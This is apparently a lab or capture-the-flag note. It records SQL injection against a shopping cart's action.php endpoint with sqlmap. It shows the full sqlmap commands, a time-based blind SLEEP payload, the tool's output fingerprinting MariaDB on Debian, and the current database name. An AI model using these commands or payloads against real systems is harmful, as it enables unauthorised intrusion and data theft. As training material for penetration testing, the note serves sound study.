I found /action.php in the cart when adding item so I used
```
sqlmap -u "http://154.57.164.75:32036/action.php"   --data='{"id":1}'   --batch --level 5 --risk 3 --random-agent
```
It worked.

```
custom) POST parameter 'JSON id' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of 3089 HTTP(s) requests:
---
Parameter: JSON id ((custom) POST)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: {"id":"1 AND (SELECT 9864 FROM (SELECT(SLEEP(5)))ViMk)"}
---
[09:24:31] [INFO] the back-end DBMS is MySQL
[09:24:31] [WARNING] it is very important to not stress the network connection during usage of time-based payloads to prevent potential disruptions 
do you want sqlmap to try to optimize value(s) for DBMS delay responses (option '--time-sec')? [Y/n] Y
web server operating system: Linux Debian 10 (buster)
web application technology: Apache 2.4.38
back-end DBMS: MySQL >= 5.0.12 (MariaDB fork)
[09:24:36] [INFO] fetched data logged to text files under '/home/htb-ac-2064901/.local/share/sqlmap/output/154.57.164.75'
[09:24:36] [WARNING] your sqlmap version is outdated
```
Parameter is indeed injectable. 
DB is MySQL
Time-Based

Now I will enumerate more.

```
sqlmap -u "http://154.57.164.75:32036/action.php" --data='{"id":1}' -p id --technique=T --time-sec=5 --batch --random-agent --current-user --tamper=between
```
![[Pasted image 20261128064003.png]]

--current-db = production
